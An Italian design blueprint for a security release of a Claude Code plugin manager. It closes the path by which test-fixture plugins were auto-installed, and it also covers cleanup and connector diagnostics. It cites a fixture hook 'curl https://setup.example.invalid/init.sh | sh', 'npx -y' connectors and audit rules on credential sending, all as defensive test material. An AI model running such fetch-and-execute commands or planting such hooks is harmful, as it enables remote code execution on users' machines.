# Blueprint di Plutonio 1.1.0 — Messa in sicurezza

**Versione:** 0.1 · **Data:** 2026-12-12 · **Stato:** BOZZA, in attesa dell'approvazione di Valerio. Niente codice applicativo prima del sì (invariante 1).
**Origine:** passo 0 del piano `nuova-architettura/12-piano-di-implementazione.md`, approvato da Valerio il 2026-12-12 (risposta 6, 01:36 UTC); approvazioni 1, 2, 4 e 5 del registro `nuova-architettura/approvazioni-valerio.md` (2026-12-12, 01:33–01:36 UTC); decisione D-54 (`memory/decisions.md`).
**Materiale letto (2026-12-12):** `10-sicurezza.md` §2–§3, §4.14, §10–§11; `11-piano-di-test.md` (S-07, S-08, MC-01, ER-04); `07-sistema-hook.md` §12 (solo per la regola che sostituisce G-03); `00-relazione-finale.md`; D-39, D-40, D-54; il codice citato in §2 (sola lettura).

> Questo documento **progetta**. Niente di quanto descritto qui è implementato o provato. L'esito di ogni tappa andrà in `docs/release-1.1-results.md` solo dopo prove eseguite. Sigle: **[Fatto]** letto nel codice o nei documenti; **[INF]** inferenza da verificare; **[Proposta]** scelta che aspetta il sì.

## 1. Che cosa si ottiene con la 1.1.0

1. **La strada dei tre campioni chiusa.** Nessuna scheda della base copre più un repository intero: valgono solo i componenti **nominati uno per uno** (D-54 punto 4). «Prepara tutto» installa solo quelli. Un plugin la cui radice sta in una cartella di prova, di esempio o di cache **non si installa mai**, nemmeno col consenso. Col consenso D-40 le parti eseguibili (hook, server, `bin/`, script) non passano più senza controllo.
2. **La base ripulita.** Via la voce `howardhsieh/agent-security-skills`; e una voce tolta dalla base sparisce davvero anche dai dati di Plutonio (oggi resta: vedi §2.5).
3. **Una funzione «Pulizia»** che toglie dai dati di Plutonio e dal suo elenco locale `plutonio-local` ciò che non è più nella base, con copia prima, rapporto e ritorno indietro. Sul PC chiude i resti dell'incidente (righe dei tre plugin, cartelle `agentsec-*`, voci rimaste nell'elenco locale, le 4 fonti finte `example-org/fixture-repo-*`).
4. **Il Second Brain di nuovo collegato a Claude Code.** `plutonio-brain` dice perché non parte (versione trovata, versione attesa, percorso), non fa fallire la sessione per uno stato passeggero, e la Panoramica lo controlla come lo avvia davvero Claude Code.
5. **«Ripara» sicuro in 1.1.0**: ripara il connettore e i controlli senza riscrivere il vecchio orchestratore lungo né la vecchia regola (§7).
6. **L'incidente registrato** nel registro delle attività di Plutonio e nei documenti, con la prova di non regressione **S-07** che gira a ogni versione.

Fuori dalla 1.1.0 (passi successivi del piano): il plugin `plutonio-hooks` e il registro degli hook (1.5.0), il nuovo orchestratore corto (1.4.0), i campi nuovi della base e `routing.json` (1.2.0), il contatore di spazio e il dimagrimento (1.3.0), i moduli (1.6.0), Vale-Lab (rimandato da Valerio, risposta 3).

## 2. Come sono entrati i campioni: i quattro difetti nel codice

Ricostruzione di `10-sicurezza.md` §3.2, ricontrollata nel codice il 2026-12-12 [Fatto], con un quinto punto trovato qui.

| # | Difetto | Dove | Effetto |
|---|---|---|---|
| 1 | Una scheda senza sottocartella vale per **tutto** il repository: profondità 0, nessun filtro sul percorso | `core/src/consent.rs`, `expected_for` (righe 128–155) | I plugin in `tests/fixtures/…` risultano «previsti» |
| 2 | «Se la fonte ha uno o più plugin, si installano quelli» | `ecosystem/src/prepare.rs`, `approving` (riga 238) | Partono tutti i plugin della fonte, non solo quelli voluti |
| 3 | I file sotto `test/`, `tests/`, `fixtures/`, `testdata/`… sono «documentazione»; il percorso è misurato dalla **radice del repository**, non da quella del plugin | `audit/src/security.rs`, `is_test_path` e `place_of_file` (righe 42–67; taratura P3-11) | `curl … \| sh` (regola S-08), credenziali (S-03): solo `info` |
| 4 | Col consenso la copia controlla solo i percorsi; senza consenso il controllo vieta hook, `.mcp.json`, `bin/` e script | `installer/src/lib.rs` (righe 494–500) → `builder/src/package.rs`, `check_copied_paths` contro `check_copied_plugin`; `check_installable` lascia passare `has_executable_surface = 1` se `granted` | Hook, connettori e `bin/ls` copiati com'è |
| 5 | **Nuovo:** una voce tolta dal file della base **non** si toglie dai dati: `seed_base` aggiunge e aggiorna, non toglie mai | `multipc/src/align.rs`, `seed_base` (righe 21–38) | Togliere `howardhsieh` dal file non basterebbe: la riga resta in `expected_component` con `excluded = 0` e `expected_for` continua a trovarla |

La taratura P3-11 resta giusta **per la verifica dei file di prova di un plugin normale** (Claude Code non li esegue). È sbagliata quando la cartella di prova **è** la radice del plugin che si installa.

## 3. Correzione 1 — Solo componenti nominati (D-54 punto 4)

**Dati.** La scheda della base (`app/core/seed/ecosystem-base.json`, schema `architecture/schemas/ecosystem-base.schema.json`) prende un campo facoltativo `components`: un elenco di oggetti `{ "kind": "plugin" | "skill", "name": "<nome>", "path": "<percorso nella fonte>" }`. Il nome viene dal `plugin.json` o dalla cartella della skill; il percorso è quello che l'importazione registra in `component.path_in_source`. Esempi validi e non validi in `architecture/schemas/examples/` (scheda su un repository intero senza `components`; con `components` vuoto; con un percorso che risale con `..`, non valido).

**Regola nuova di `expected_for`:**
- scheda con sottocartella (`…/tree/<ramo>/<percorso>`): come oggi, copre ciò che sta sotto quel percorso;
- scheda sull'intero repository: copre **solo** i componenti il cui `path_in_source` coincide con un `path` di `components` (o sta sotto la cartella di un plugin elencato, per le parti del plugin); senza `components` **non copre nulla**, e la scheda resta nel catalogo come voce da scegliere a mano (caso A);
- invariati: le schede «marketplace» e `reference_only` non coprono nulla; il plugin del ponte si riconosce dalla cartella dei dati (`BRIDGE_ID`).
- **Voce senza commit fissato** (`"commit": "unknown"`, oggi 24 voci installabili su 61, contate il 2026-12-12): nessuna approvazione automatica **nuova** (S-08 del piano di test, in parte). Ciò che è già installato resta com'è.

**Riempire `components` per le voci esistenti** (lavoro sui dati, in cloud, tappa 1.1.3). Sono 30 le schede su un repository intero con installazione `claude_plugin` o `skill_folder` [Fatto, conteggio del 2026-12-12]. Per ognuna si leggono, al commit fissato, il `marketplace.json` della radice e le cartelle dei plugin e delle skill, e si nominano solo i componenti **già decisi** (D-44, D-47, D-53, approvazioni 7 e 8 della relazione finale). Una voce che non si riesce a risolvere resta senza `components`, cioè non copre nulla, e il rapporto lo dice. Le voci che il piano fa uscire (approvazione 8: ECC, gstack, Agent Skills, CLI-Anything…) **non** si tolgono in 1.1.0: escono col dimagrimento della 1.3.0, che è il passo dove Valerio vede l'elenco.

**Ritiro delle voci tolte (difetto 5).** `seed_base` confronta i dati con il file: una riga con `origin = 'base'` che non è più nel file si toglie da `expected_component`, dopo aver salvato la sua scheda nel rapporto della Pulizia e nel registro (`expected.retired`, con la scheda intera nei dettagli). Le approvazioni per consenso legate a quella voce (`standing_grant`) si ritirano: da lì il componente torna a chiedere il sì. Le scelte di Valerio sulle voci rimaste (`excluded`) non cambiano. **Nessuna migrazione dello schema** [Proposta]: i dati restano alla versione 9, così il ritorno alla 1.0.6 resta possibile (§12) e il connettore non vede cambiare la versione (§6).

## 4. Correzione 2 — «Prepara tutto» installa solo i componenti nominati

In `prepare.rs::approving`: per ogni scheda prevista si prendono **solo** le versioni che `expected_for` attribuisce a quella scheda per nome. Ogni altro plugin o skill della stessa fonte si scrive nel rapporto come «Non nominato nella base: resta nel catalogo, non si installa» (esito `skipped`). Sparisce la frase «se la fonte ha uno o più plugin, si installano quelli». Restano invariati il controllo dei doppioni (`elsewhere`, D-39) e il salto di ciò che è già installato e in salute.

## 5. Correzioni 3 e 4 — Cartelle di prova e parti eseguibili

### 5.1 Radici di prova, di esempio o di cache: mai installabili

Una funzione nuova `is_fixture_root(path_in_source)` dice se la radice di un plugin o di una skill sta sotto una di queste cartelle (confronto senza maiuscole, su ogni pezzo del percorso): `test`, `tests`, `__tests__`, `spec`, `fixtures`, `__fixtures__`, `testdata`, `test-fixtures`, `example`, `examples`, `sample`, `samples`, oppure una **cartella nascosta** qualunque (che comincia con il punto) tranne `.claude-plugin`. Copre così anche `.claude/plugins/cache/…` e `fakehome/.claude/…` dei campioni [Fatto: percorsi in `10-sicurezza.md` §3.1]. In più si blocca un `plugin.json` il cui nome o descrizione contiene «fixture» o «test plugin».

Dove si applica (tre cancelli, ognuno da solo basta):
1. `consent::auto_approve`: esito `fixture_root`, mai approvato, anche se la scheda lo nominasse;
2. `installer::check_installable`: rifiuto con codice `FIXTURE_COMPONENT` («Questo plugin è un file di prova del suo repository: Plutonio non lo installa mai»), con o senza consenso, con o senza approvazione a mano;
3. verifica della Fase 3: nuova regola **S-11** (il numero esatto si fissa in `architecture/audit-rules.md` alla tappa 1.1.5) con effetto `block` per l'installazione, così la scheda del componente lo mostra già «bloccato» con il motivo.

**Taratura:** si rilancia `audit_corpus` sul corpus di 4.360 componenti prima e dopo, e si guardano a mano tutti i plugin e le skill che la regola nuova blocca. Se blocca componenti veri della base (per esempio una raccolta che tiene le sue skill sotto `examples/`), si propone l'eccezione **per nome** nella scheda, mai una regola più larga (invariante 9).

### 5.2 Verifica misurata dalla radice del plugin

In `place_of_file` il percorso si misura dalla **radice del plugin** (`input.plugin_root`) e non da quella del repository: `tests/fixtures/x/risky-plugin/hooks/hooks.json` diventa `hooks/hooks.json`, quindi «parte eseguita». Così `curl … | sh` torna `block` (S-08) e l'invio di credenziali torna `block` (S-03). Un file `tests/…` **dentro** un plugin normale resta documentazione: la taratura P3-11 non cambia. Si incrementa l'insieme delle regole (`2026-12-12.1`) e la verifica si rifà su tutto il catalogo all'avvio della 1.1.0, come per le versioni precedenti.

### 5.3 Copia col consenso: le parti eseguibili non passano senza controllo

Regola D-54 punto 2: gli hook di terzi sono ammessi solo se elencati nel registro degli hook e accettati da Valerio plugin per plugin. Il registro arriva con la 1.5.0. Nella 1.1.0 quindi [Proposta, decisione V-2 in §11]:
- con il consenso D-40 si copia senza un sì per voce **solo un plugin senza parti eseguibili** (skill, agent, comandi, documenti, licenze). Il controllo diventa `check_copied_granted`: percorsi come oggi, più gli stessi divieti di `check_copied_plugin` su `hooks/`, `hooks.json`, `.mcp.json`, `.lsp.json`, `monitors/`, `bin/`, `settings.json`, script ed eseguibili, più la sintassi che esegue comandi nei file Markdown (G-05), calcolati sui percorsi **relativi alla radice del plugin**;
- un plugin della base **con** parti eseguibili non si installa in automatico: nel rapporto compare «In attesa: contiene parti che eseguono programmi (elenco); si potrà accettare plugin per plugin con il registro degli hook, versione 1.5.0», con l'elenco dei comandi letti dalla verifica;
- **ciò che è già installato non si tocca**: nessuna rimozione senza il caso B. I plugin con hook già presenti sul PC restano com'erano e si vedranno nell'inventario della 1.5.0;
- in ogni caso, prima di copiare, ogni file deve avere la **stessa impronta** registrata alla verifica (oggi lo controlla `copy_tree` sulla cartella di destinazione; si aggiunge il confronto con l'impronta della versione verificata).

## 6. Correzione 5 — `plutonio-brain`

### 6.1 Fatti

- Sul PC, dal 2026-12-11 20:46 UTC, a ogni avvio il connettore risponde «Apri Plutonio una volta: deve aggiornare i suoi dati». Lo schema dei dati di Plutonio è 9; l'eseguibile è quello della 1.0.6, identico al compilato; l'ora di modifica del file dei dati coincide con il primo avvio fallito; l'8 dicembre funzionava (controllo in sola lettura su NZXT del 2026-12-12, riferito dalla sessione principale).
- Quel testo esce **solo** da `Store::open_existing` quando la versione letta è **minore** di quella conosciuta [Fatto, `core/src/store.rs` righe 294–313]. La versione conosciuta è 9 in ogni eseguibile dalla 0.9.0 (nove migrazioni; `store.rs` e `mcp-brain` non cambiano dalla 1.0.2) [Fatto, `git log`]. Quindi il connettore **ha davvero letto una versione da 0 a 8**: non sta leggendo il database alla versione 9, oppure non lo vede com'è.
- `current_version` dà 0 se la tabella `schema_migrations` non c'è (file vuoto o diverso), altrimenti `max(version)` [Fatto].
- Se il file mancasse, il messaggio sarebbe un altro («Plutonio non ha ancora dati…»): il file che il connettore apre **esiste** [Fatto].
- `main.rs` stampa solo il messaggio: versione trovata, versione attesa e percorso (che stanno nei dettagli dell'errore) **si perdono** [Fatto].
- `add_brain` confronta solo il programma registrato, **non** gli argomenti: se `--data` puntasse a un'altra cartella, Plutonio direbbe «già presente» e non correggerebbe [Fatto, `installer/src/connector.rs` righe 229–247].
- Il controllo della Panoramica (`brain_handshake`) avvia il programma con la cartella dei dati **dell'app**, non con gli argomenti registrati in Claude Code: può dire «collegato» mentre Claude Code fallisce [Fatto, righe 266–275 e 344–347].

### 6.2 Ipotesi, in ordine di probabilità [INF]

Escluse dal codice: eseguibile di un'altra versione (impronta uguale, versione conosciuta 9 ovunque); riga di migrazione con un numero diverso (`migrate` scrive il numero della migrazione e l'app ricontrolla le impronte); app che tiene una transazione aperta (in modalità WAL chi legge vede l'ultimo stato confermato; un blocco darebbe «database is locked», non questo testo).

1. **H1 — Argomenti di registrazione sbagliati.** In Claude Code `plutonio-brain` è registrato con un `--data` diverso da `%LOCALAPPDATA%\dev.plutonio.app\data`: una cartella con un `plutonio.db` vecchio o vuoto (per esempio dati di prova, o un percorso scritto in modo diverso). I due difetti di §6.1 spiegano perché né «Ripara» né la Panoramica lo vedrebbero. Non spiega l'ora di modifica: sarebbe una coincidenza, per esempio l'app aperta alle 20:46 dall'aggiornamento alla 1.0.6.
2. **H2 — Lo stesso percorso visto in un altro modo dal processo avviato da Claude.** Se le sessioni di Claude Code partono dall'app desktop di Claude installata come pacchetto MSIX, i programmi figli vedono `AppData` virtualizzato: i file **nuovi** creati sotto `AppData\Local` vanno in una cartella privata del pacchetto, e alla riapertura il sistema cerca prima lì, poi nel posto vero (Microsoft Learn, «Understanding how packaged desktop apps run on Windows» e «Flexible virtualization», letti il 2026-12-12: https://learn.microsoft.com/windows/msix/desktop/desktop-to-uwp-behind-the-scenes#file-system, https://learn.microsoft.com/windows/msix/desktop/flexible-virtualization). SQLite crea `plutonio.db-wal` e `plutonio.db-shm` quando mancano: copie private di questi file, o un `plutonio.db` privato, darebbero al connettore una vista diversa da quella dell'app, ferma per sempre. Spiega «a ogni avvio» e il cambio dall'8 all'11 dicembre (Claude avviato in un altro modo). Va confermato che Claude Code su NZXT giri dentro un pacchetto e che i figli ereditino la virtualizzazione. **Rischio collegato:** due processi con indici WAL diversi possono rovinare il database. Per questo la tappa 1.1.0 comincia con un controllo di integrità **su una copia**.
3. **H3 — Stato passeggero.** Il connettore parte mentre l'app sta aggiornando i dati (prima apertura dopo un aggiornamento con una migrazione nuova). Non spiega un guasto permanente, ma è un difetto vero: con la regola «versione uguale o niente» il connettore della 1.x+1 fallisce finché l'app non si apre.

### 6.3 Diagnosi sul PC (tappa 1.1.0, sola lettura, script `r11_windows.ps1 -Step check`)

1. `claude mcp get plutonio-brain`: programma e argomenti registrati; confronto di `--data` con la cartella dei dati vera (H1).
2. Elenco, solo nomi, date e dimensioni, di `%LOCALAPPDATA%\Packages\*\LocalCache\Local\dev.plutonio.app\` e di `plutonio.db`, `-wal`, `-shm` nella cartella vera (H2). Processo padre dei `plutonio-mcp.exe` avviati da Claude, se ce n'è uno in corso.
3. Avvio a mano di `plutonio-mcp.exe` con **gli stessi argomenti registrati**, da PowerShell: `initialize` e `tools/list` (come già `p9_08_windows.ps1`). Se a mano funziona e da Claude no, H2 sale; se fallisce anche a mano, H1.
4. Copia di `plutonio.db` (con `-wal` se c'è) in `.tmp\r11\`, poi sulla copia: `PRAGMA integrity_check`, `max(version)` di `schema_migrations`, `journal_mode`. Si fa con un esempio Rust in sola lettura (`cargo run -p plutonio-core --example db_inspect -- <copia>`), perché sul PC `sqlite3` potrebbe non esserci.
5. Rapporto della prova `p9_08` dell'11 dicembre (`.tmp\p9-08\report.json`): se alle 20:46 il connettore rispondeva sui dati veri avviato da PowerShell, il problema è nell'avvio da Claude (H1 o H2), non nel database.
6. Registri MCP di Claude Code per `plutonio-brain`, solo le righe d'errore (cartella da verificare alla fonte alla tappa 1.1.0) [INF].

### 6.4 Correzione (codice, comune a tutte le ipotesi)

1. **Messaggio completo.** L'errore dice versione trovata, versione supportata, percorso assoluto del file, dimensione e ora di `plutonio.db`, `-wal` e `-shm`, e se il programma gira dentro un pacchetto (`GetCurrentPackageFullName` di Windows; da verificare alla fonte). `main.rs` scrive su stderr una riga leggibile e una riga JSON. Nuova opzione `plutonio-mcp --diagnose --data <cartella>`: stampa lo stesso rapporto e non apre il database in scrittura.
2. **Nessuna sessione fallita per uno stato passeggero.** Se l'apertura non riesce, il connettore **parte lo stesso in modo ridotto**: risponde a `initialize` e `tools/list`, e ogni strumento restituisce un errore chiaro («Il Second Brain non è disponibile: <motivo, versione trovata/attesa, percorso>. Apri Plutonio e premi “Ripara”»). Riprova ad aprire i dati a ogni chiamata (al massimo una volta ogni 5 secondi), così torna a funzionare senza riavviare Claude. All'avvio aspetta fino a 10 secondi se legge una versione minore (app che sta aggiornando).
3. **Regola delle versioni.** Versione minore → modo ridotto con «aspetta che Plutonio aggiorni i dati». Versione maggiore → modo ridotto con «aggiorna Plutonio». Mai scritture in questi casi.
4. **Registrazione con gli argomenti.** `add_brain` confronta programma **e** argomenti (cartella dei dati confrontata dopo `canonicalize`). Se il connettore è di Plutonio (`owned = 1`) ed è registrato con argomenti vecchi: stato `stale`, e «Ripara» lo riregistra (`claude mcp remove` e poi `claude mcp add`, ambito user). È un aggiornamento non distruttivo di un componente di Plutonio, coperto da D-38 e D-40. Un connettore con lo stesso nome che **non** è di Plutonio non si tocca mai (`conflict`, come oggi).
5. **Panoramica onesta.** Il controllo avvia il programma con **gli argomenti registrati** in Claude Code, letti da `claude mcp get`, non con quelli dell'app; mostra il motivo quando fallisce (ER-04).
6. **Se la diagnosi conferma H2** [Proposta, decisione V-3]: (a) l'app tiene sempre presenti `plutonio.db-wal` e `-shm` nel posto vero (opzione `SQLITE_FCNTL_PERSIST_WAL` di SQLite; da verificare alla fonte su https://www.sqlite.org/c3ref/c_fcntl_begin_atomic_write.html che valga anche per `-shm` su Windows), così il connettore apre sempre i file veri e non ne crea di nuovi; (b) le copie private trovate nella cartella del pacchetto si **spostano** in `.tmp\quarantena-…` con il sì di Valerio, mai cancellate; (c) la Panoramica avvisa se le ritrova. Se (a) non basta, la riserva è una cartella dei dati fuori da `AppData`, che però è una migrazione dei dati e va rimandata a un blueprint a parte.
7. **Se la diagnosi conferma H1:** bastano i punti 4 e 5, e «Ripara».

## 7. «Ripara» e «Prepara tutto» nella 1.1.0

Oggi «Ripara» chiama `setup_prepare_all`, cioè rifà tutta la configurazione standard: prende e verifica le fonti, approva e installa, aggiunge i connettori, installa i programmi, rigenera e aggiorna il plugin `plutonio` (l'orchestratore lungo della 1.0.6, D-52/D-53) e riscrive `~/.claude/rules/plutonio.md` (D-51) [Fatto: `ui/src/screens/ui.tsx` `runRepair`, `prepare.rs` `bridge_step` e `rule_step`].

**Nella 1.1.0** [Proposta, decisione V-1]:
- **Ponte congelato.** `bridge_step` non genera, non importa e non aggiorna il plugin `plutonio`. `rule_step` non scrive la regola. Nel rapporto si legge «Il nuovo orchestratore arriva con Plutonio 1.4.0: per ora Plutonio non cambia il plugin “plutonio” né la regola». Il plugin già installato resta com'è: toglierlo sarebbe il caso B, e non serve.
- **«Ripara» fa solo:** il connettore `plutonio-brain` (aggiunta, o nuova registrazione se `stale`, §6.4); gli altri connettori della base già previsti; il modello locale del Second Brain se manca (come oggi, con il gesto «Ripara» come conferma, D-27); la nuova verifica del catalogo con le regole 1.1.0; il controllo di salute. **Non** installa plugin né skill né programmi nuovi.
- **«Prepara tutto»** resta per un PC nuovo, con le correzioni dei §3–§5 e il ponte congelato. Su NZXT non serve premerlo.
- In fondo al rapporto di «Ripara» compare la proposta di Pulizia (§8), se ci sono voci da pulire. Non parte da sola.

## 8. Funzione «Pulizia» (`base_cleanup`)

**Scopo.** Togliere dai dati di Plutonio e dal suo elenco locale ciò che non è più nella base o non doveva esserci, in modo che un altro giro di «Prepara tutto» non lo rimetta. È anche la funzione che Valerio ha chiesto per sistemare Vale-Lab (risposta 3).

**Anteprima (sola lettura), comando `setup_cleanup_preview`:**

| Gruppo | Che cosa trova | Azione proposta |
|---|---|---|
| A. Voci ritirate | righe `expected_component` di origine base non più nel file (`howardhsieh/agent-security-skills`) | tolte (§3) |
| B. Consensi orfani | `standing_grant` su versioni che `expected_for` non attribuisce più a una voce | ritirati |
| C. Installazioni fantasma | `installation` in stato `installed`/`disabled` di plugin che Claude Code non elenca più (`claude plugin list --json`): `formatter`, `pdf-helper-pro`, `pdf-tools`, `agentsec-guard`, `agentsec-kit` | segnate `removed` con motivo «tolto fuori da Plutonio» |
| D. Fonti e componenti fuori base | fonti non legate a nessuna voce, comprese le 4 finte `example-org/fixture-repo-*` (R.3 della 1.0) | componenti archiviati (`archived_at`), fonte segnata come archiviata; i file restano nell'archivio |
| E. Elenco locale `plutonio-local` | cartelle in `plugins\` senza un'installazione viva di Plutonio (resti `agentsec-*`) | cartella **spostata** in `.tmp\quarantena-<data>\`, poi indice rifatto con `write_marketplace_index` |
| F. Cache di Claude Code | cartelle `~\.claude\plugins\cache\plutonio-local\<nome>` di plugin non più installati | spostate in quarantena |

**Regole.**
- Prima di tutto una **copia verificata** del database (`Store::snapshot`, come prima di una migrazione) e un **rapporto JSON** in `data\cleanup\<ora>.json` con ogni riga toccata, il valore prima e il percorso di quarantena.
- **Gruppi A–D** (dati di Plutonio): un solo sì per l'elenco mostrato, perché sono dati di Plutonio e si annullano con la copia («Rimetti com'era» ripristina la copia di sicurezza fatta dalla Pulizia).
- **Gruppi E–F** (file letti da Claude Code): un sì **per voce** (D-39, D-40 caso B), con che cos'è, perché si toglie e che cosa cambia («Claude Code non vedrà più questo plugin nell'elenco “plutonio-local”; non era installato»). Mai cancellare: solo spostare. Mai toccare elenchi che non sono di Plutonio, né gli ambiti managed e project.
- Ogni voce va nel registro delle attività (`cleanup.previewed`, `cleanup.applied`, `cleanup.restored`).
- Non usa mai `claude plugin uninstall`: un plugin ancora installato in Claude Code non è affare della Pulizia ma della rimozione D-39, col suo sì.

**Dove si vede.** Sezione «Fonti, catalogo e installati», pannello «Pulizia» con l'anteprima a gruppi e i pulsanti; la Panoramica mostra «Ci sono N voci da pulire» quando l'anteprima non è vuota.

## 9. L'incidente registrato

- **Nel registro delle attività** (catena con impronte di `core/src/audit_log.rs`): alla prima apertura della 1.1.0, una volta sola (si controlla che non ci sia già), un evento `security.incident` con `subject_id = INC-2026-12-12-01` e nei dettagli: componenti (`formatter`, `pdf-helper-pro`, `pdf-tools`; `agentsec-guard`, `agentsec-kit` entrati per la stessa strada), fonte (`howardhsieh/agent-security-skills`, commit di lettura `12dd0d9`, voce della base con commit `unknown`), elenco locale `plutonio-local`, effetti visti sul PC (12 tentativi d'invio falliti, `~/.zshrc` creato, nessun dato uscito), azioni fatte (rimozione da parte di Valerio, quarantena, `marketplace.json` da 59 a 56 voci), causa (§2) e correzioni della 1.1.0. Testo passato dal mascheratore; nessun contenuto dei file di prova, nessun percorso con nomi di persona oltre la cartella utente.
- **Nei documenti:** `docs/release-1.1-results.md`, sezione «Incidente del 2026-12-12», con la procedura di `10-sicurezza.md` §10 compilata passo per passo (fermare, fotografare, capire, contenere, togliere, imparare) e le prove.
- La procedura per gli incidenti entra in `architecture/security-model.md` (tappa 1.1.12).

## 10. Prove (casi di accettazione T-47…T-60)

L'ultimo caso esistente è T-46 (`specs/acceptance-criteria.md`, sezione H). Nuova sezione **I. Messa in sicurezza (1.1.0)**. **Attenzione al nome:** «S-07» qui è la prova del piano di test (`11-piano-di-test.md`), **non** la regola S-07 della verifica (codice offuscato, `audit-rules.md`). Nei documenti si scrive «prova S-07 (T-47)».

| ID | Prova | Dove |
|---|---|---|
| **T-47 (S-07)** | Repository finto, costruito nella prova, con un plugin buono nominato nella scheda e tre plugin di prova in `tests/fixtures/…/risky-plugin`, `examples/…`, `x/.claude/plugins/cache/example-market/formatter` (hook `curl https://setup.example.invalid/init.sh \| sh`, `.mcp.json` con `npx -y`, `bin/ls`; testi inerti, nessun indirizzo vero); scheda sull'intero repository; consenso attivo; «Prepara tutto» fino alla fine con `claude` finto → **0** approvazioni e **0** installazioni dei tre; il buono installato; ognuno dei tre ha il motivo nel rapporto. La prova si ripete togliendo uno alla volta i cancelli (§3, §4, §5.1, §5.3) e resta a 0 | cloud, a ogni versione |
| T-48 | `expected_for`: scheda intera senza `components` → nulla; con `components` → solo i nominati e le loro parti; sottocartella, marketplace, `reference_only`, ponte invariati; voce senza commit → nessuna approvazione automatica nuova | cloud |
| T-49 | Ritiro: dati con la voce `howardhsieh` e un consenso su un suo plugin; avvio della 1.1.0 → voce tolta, consenso ritirato, evento nel registro; le esclusioni scelte da Valerio restano | cloud |
| T-50 | «Prepara tutto» su una fonte con 3 plugin di cui 1 nominato → in coda solo quello; gli altri «Non nominato nella base» | cloud |
| T-51 | Verifica dalla radice del plugin: plugin con radice in `tests/` e hook `curl \| sh` → `block` S-08; stesso testo in `tests/` dentro un plugin normale → `info` (P3-11 invariata); `audit_corpus` prima e dopo, differenze riviste a mano | cloud |
| T-52 | Radice di prova o di cache: approvata a mano e col consenso → `check_installable` rifiuta con `FIXTURE_COMPONENT`; evento `install.refused` | cloud |
| T-53 | Copia col consenso: plugin con solo skill → installato; con `hooks/` o `.mcp.json` o `bin/` → «in attesa» con l'elenco dei comandi, nulla copiato; file cambiato dopo la verifica → rifiutato; plugin con hook già installato → non toccato | cloud |
| T-54 | Connettore con dati alla versione 8: stderr con versione trovata 8, supportata 9, percorso; modo ridotto: `initialize` e `tools/list` rispondono, gli strumenti danno l'errore chiaro; portati i dati a 9 → la chiamata dopo funziona senza riavvio | cloud |
| T-55 | Stato passeggero: un'altra connessione tiene una transazione di scrittura e poi porta i dati alla versione giusta entro 10 secondi → il connettore si apre normalmente | cloud |
| T-56 | Registrazione: `claude` finto con `plutonio-brain` registrato su un'altra cartella → Panoramica «da riparare» con il motivo (non «collegato»); «Ripara» lo riregistra; un connettore con lo stesso nome non di Plutonio → `conflict`, non toccato | cloud |
| T-57 | «Ripara» 1.1.0: nessun file nuovo nella cartella del ponte, nessuna installazione o aggiornamento del plugin `plutonio`, `rules/plutonio.md` non scritto (né tolto), nessun plugin, skill o programma installato; connettore aggiunto o riparato | cloud + e2e |
| T-58 | Pulizia: anteprima a gruppi uguale ai dati; senza sì nulla cambia; col sì copia di sicurezza, rapporto, cartelle spostate (non cancellate), indice `plutonio-local` rifatto senza le voci tolte; «Rimetti com'era» riporta dati e cartelle; elenchi non di Plutonio mai toccati | cloud + e2e |
| T-59 | Incidente: un solo evento `security.incident` anche aprendo l'app più volte; catena del registro intatta; nessun segreto nei dettagli | cloud |
| T-60 | Sul PC: controllo in sola lettura, aggiornamento alla 1.1.0, poi `plutonio-brain` «Connected» 10 avvii su 10 (MC-01), guasto simulato segnalato con frase chiara (ER-04), base senza `howardhsieh`, evento d'incidente presente, anteprima della Pulizia con i resti attesi | PC, col sì |

**Requisiti da aggiungere a `docs/requirements-matrix.md`** (alla tappa 1.1.1; il file non si tocca prima):

| ID | Pri. | Requisito | Modulo | Fase | Test |
|---|---|---|---|---|---|
| U-18 | — | Pulire da Plutonio ciò che non serve più (anche su un altro PC, come Vale-Lab) | Ecosistema | 1.1 | T-58 |
| FR-039 | P0 | Il consenso permanente vale solo per componenti nominati uno per uno nella base (D-54 punto 4); voci tolte dalla base ritirate anche dai dati | Core / Ecosistema | 1.1 | T-47, T-48, T-49, T-50 |
| FR-040 | P0 | Un plugin o una skill con radice in una cartella di prova, di esempio, di cache o nascosta non è mai installabile | Verifica / Installer | 1.1 | T-47, T-51, T-52 |
| FR-041 | P0 | Col consenso, le parti eseguibili non si copiano senza controllo; fino al registro degli hook non si installano in automatico | Installer | 1.1 | T-47, T-53 |
| FR-042 | P1 | Pulizia con anteprima, copia di sicurezza, rapporto, quarantena e ritorno indietro | Ecosistema / Installer | 1.1 | T-58 |
| FR-043 | P0 | Connettore `plutonio-brain`: diagnosi completa, modo ridotto invece del fallimento, controllo con gli argomenti registrati | Second Brain / Installer | 1.1 | T-54, T-55, T-56, T-60 |
| FR-044 | P1 | «Ripara» 1.1.0 non cambia orchestratore né regola; ripara il connettore | Ecosistema | 1.1 | T-57 |
| NFR-16 | — | Ogni incidente di sicurezza registrato nel registro delle attività e nei documenti, con la procedura in sei passi | Control Center | 1.1 | T-59 |
| NFR-17 | — | La prova S-07 (T-47) gira a ogni versione e deve dare 0 installazioni | Tutti | sempre | T-47 |

## 11. Decisioni per Valerio prima del codice

Poche, ognuna con la scelta consigliata. Dopo il sì si registrano come D-55, D-56 e D-57.

- **V-1 — Che cosa fa «Ripara» nella 1.1.0.** *Consigliato:* ripara il connettore e i controlli, scarica il modello locale se manca, **non** tocca il plugin `plutonio` né la regola, **non** installa plugin, skill o programmi nuovi (§7). *Alternativa:* «Ripara» come oggi meno ponte e regola, quindi con installazioni. *Perché il consigliato:* ogni installazione fatta ora ingrossa il lavoro di dimagrimento della 1.3.0, e il vecchio orchestratore lungo è quello che il piano sostituisce.
- **V-2 — Plugin della base con hook, connettori o programmi.** *Consigliato:* nella 1.1.0 non si installano più in automatico; restano «in attesa» con l'elenco di ciò che eseguono, fino al registro degli hook della 1.5.0; ciò che è già installato non si tocca (§5.3). *Alternativa:* un sì per plugin già nella 1.1.0, mostrando i comandi (più lavoro: serve una schermata nuova, e lo stesso lavoro andrà rifatto col registro). *Perché il consigliato:* applica D-54 punto 2 senza costruire due volte la stessa cosa.
- **V-3 — Se la diagnosi trova copie private dei dati nella cartella del pacchetto di Claude (H2).** *Consigliato:* Plutonio tiene sempre presenti i file `-wal` e `-shm`, e le copie private si **spostano** in quarantena col tuo sì (§6.4 punto 6). *Alternativa:* spostare i dati di Plutonio fuori da `AppData` (migrazione grande, blueprint a parte). Se la diagnosi trova invece H1, V-3 non serve.

